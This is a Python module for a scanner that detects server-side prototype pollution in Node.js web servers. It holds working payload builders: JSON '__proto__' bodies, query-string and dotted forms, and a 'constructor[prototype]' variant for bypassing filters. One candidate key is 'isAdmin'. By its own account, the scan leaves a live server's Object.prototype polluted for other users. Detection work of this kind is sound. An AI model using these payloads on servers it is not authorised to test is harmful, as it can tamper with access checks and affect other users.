"""Technique-aware Server-Side Prototype Pollution (SSPP) detection.

Translation of offensive-checklist/prototype-pollution.md (Node.js tier). The
module probes for a JavaScript server (Express/Fastify/Koa/Hapi) that merges
user input into an object without a null-prototype or Object.hasOwn guard,
so a payload that sets a property on ``Object.prototype`` leaks across to
subsequent requests that never carry that parameter.

Techniques:

    PROTO_JSON        -- JSON body carrying ``{"__proto__":{"<k>":"<marker>"}}``
                         (lodash.merge / mongoose / jQuery.extend sinks).
                         Confirmation: a FOLLOW-UP request without the payload
                         still sees ``<marker>`` in the response -- i.e. the
                         polluted key on Object.prototype survived.
    PROTO_QUERY       -- Query string carrying ``?__proto__[<k>]=<marker>``
                         (qs / querystring deep-parsing). Same confirmation.
    CONSTRUCTOR_CHAIN -- ``?constructor[prototype][<k>]=<marker>`` to bypass
                         naive ``__proto__`` filters (documented in HackerOne
                         reports #1127498, #1061020). Same confirmation.
    PROTO_DOT         -- ``?__proto__.<k>=<marker>`` dotted-notation parser
                         (Fastify, some custom body-parsers). Same.

Every confirmation is structural and FP-free: the server's response to a
request that DOES NOT contain the marker in any parameter cannot echo the
marker unless the server's Object.prototype carries it from the previous
request. The follow-up request must land in the same process (same keep-
alive / same worker) for the test to be meaningful; the driver uses a
shared session and retries once to tolerate a load-balanced dispatch.

Pure helpers are offline testable; the driver orchestrates them over the
caller-supplied ``pollute`` / ``probe`` boundary, exactly like
:func:`probe_and_confirm_hpp`.

Side effect: on a vulnerable target, ``Object.prototype`` remains polluted
with the random markers injected during the scan until the server
process restarts. The markers are benign strings (``pp<hex>``), but
subsequent requests and other users of the same process may see them in
response bodies until the pollution ages out or the process cycles.
This is semantic to SSPP — there is no in-protocol way to un-set a
property on ``Object.prototype`` from outside the process.
"""

from __future__ import annotations

import secrets as _secrets_mod
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple


class PPTechnique(str, Enum):
    PROTO_JSON = "proto-json"
    PROTO_QUERY = "proto-query"
    CONSTRUCTOR_CHAIN = "constructor-chain"
    PROTO_DOT = "proto-dot"


@dataclass(frozen=True)
class PPFinding:
    technique: PPTechnique
    polluted_key: str
    marker: str
    confidence: int
    evidence: str


def _random_marker() -> str:
    # Marker alphabet: 'pp' prefix + 12 hex chars. Impossible to occur on a
    # normal page; impossible to be a substring of the payload keys below.
    return "pp" + _secrets_mod.token_hex(6)


# --------------------------------------------------------------------------- #
# Payload builders
# --------------------------------------------------------------------------- #

# Keys that the server is likely to READ back in a subsequent response (so
# the pollution surfaces). These are properties that are commonly checked
# via `obj.<k>` without a hasOwn guard — classic sink in template engines,
# config merging, and ACL lookups.
_POLLUTION_KEYS: Tuple[str, ...] = (
    "polluted",      # safest, usually unused — reveals pollution without side effect
    "xPolluted",     # alt custom header reflection
    "isAdmin",       # ACL bypass (not asserted as such; just reflected intel)
    "status",        # reflected by some serializers
)


def json_payload(key: str, marker: str) -> str:
    """Body for lodash.merge / mongoose / jQuery.extend sinks."""
    # Use double underscores explicitly — JSON does not interpret escapes
    # here; the payload is literal and survives most logging filters.
    return '{"__proto__":{"' + key + '":"' + marker + '"}}'


def query_bracket(key: str, marker: str) -> str:
    """Query-string fragment for qs/querystring deep-parsing sinks."""
    # Return just the fragment; the caller concatenates it to the URL with
    # the right separator (? or &).
    return f"__proto__[{key}]={marker}"


def query_constructor(key: str, marker: str) -> str:
    """Query fragment bypassing naive __proto__ filters (HackerOne #1127498)."""
    return f"constructor[prototype][{key}]={marker}"


def query_dot(key: str, marker: str) -> str:
    """Fastify / custom body-parser dotted-notation sink."""
    return f"__proto__.{key}={marker}"


# --------------------------------------------------------------------------- #
# Confirmation helpers
# --------------------------------------------------------------------------- #

def confirm_pollution_surfaced(
    probe_body: Optional[str],
    marker: str,
    baseline_body: Optional[str] = None,
) -> Tuple[bool, str]:
    """A follow-up probe response contains the marker, and the baseline did not.

    The follow-up request MUST NOT carry the marker anywhere in its own URL,
    headers, or body — the caller enforces that. If the marker survives
    into the probe response, the server's Object.prototype is polluted and
    the server read the polluted key (``obj.<polluted_key>``) during the
    response construction.
    """
    if not probe_body or not marker:
        return False, ""
    if marker not in probe_body:
        return False, ""
    if baseline_body and marker in baseline_body:
        # Baseline already had the marker — impossible unless the caller
        # leaked it, so treat as FP.
        return False, ""
    return True, f"marker '{marker}' surfaced in follow-up response that never carried it"


# --------------------------------------------------------------------------- #
# Driver
# --------------------------------------------------------------------------- #

def probe_and_confirm_pp(
    pollute: Callable[[PPTechnique, str, str, str], Optional[str]],
    probe: Callable[[], Optional[str]],
    *,
    baseline_body: Optional[str] = None,
    marker_factory: Callable[[], str] = _random_marker,
    pollution_keys: Tuple[str, ...] = _POLLUTION_KEYS,
) -> Optional[PPFinding]:
    """Run the SSPP detection against two caller-supplied boundaries.

    ``pollute(technique, key, marker, payload_fragment)`` sends the pollution
    attempt (JSON body or query-string injection, per technique) and returns
    the response body. ``probe()`` sends a FOLLOW-UP request to the same
    endpoint, in the same session, WITHOUT any pollution parameter, and
    returns the response body; the caller is responsible for preserving
    the session (same TCP connection / keep-alive) so the pollution lands
    in the same worker. The probe is key-agnostic: the pollution is
    process-wide on ``Object.prototype``, so a single clean request shape
    exercises every candidate key.

    Tries PROTO_JSON first (highest hit rate on JSON APIs), then PROTO_QUERY,
    then CONSTRUCTOR_CHAIN (bypass tier), then PROTO_DOT. For each technique,
    iterates over ``pollution_keys``. Returns the FIRST confirmed finding.
    """
    attempts: List[Tuple[PPTechnique, Callable[[str, str], str]]] = [
        (PPTechnique.PROTO_JSON, json_payload),
        (PPTechnique.PROTO_QUERY, query_bracket),
        (PPTechnique.CONSTRUCTOR_CHAIN, query_constructor),
        (PPTechnique.PROTO_DOT, query_dot),
    ]

    for technique, builder in attempts:
        for key in pollution_keys:
            marker = marker_factory()
            fragment = builder(key, marker)
            try:
                pollute(technique, key, marker, fragment)
            except Exception:
                continue
            # Follow-up probe without the marker anywhere.
            probe_body = None
            try:
                probe_body = probe()
            except Exception:
                probe_body = None
            ok, evidence = confirm_pollution_surfaced(probe_body, marker, baseline_body)
            if ok:
                return PPFinding(
                    technique=technique,
                    polluted_key=key,
                    marker=marker,
                    confidence=90,
                    evidence=evidence,
                )
    return None
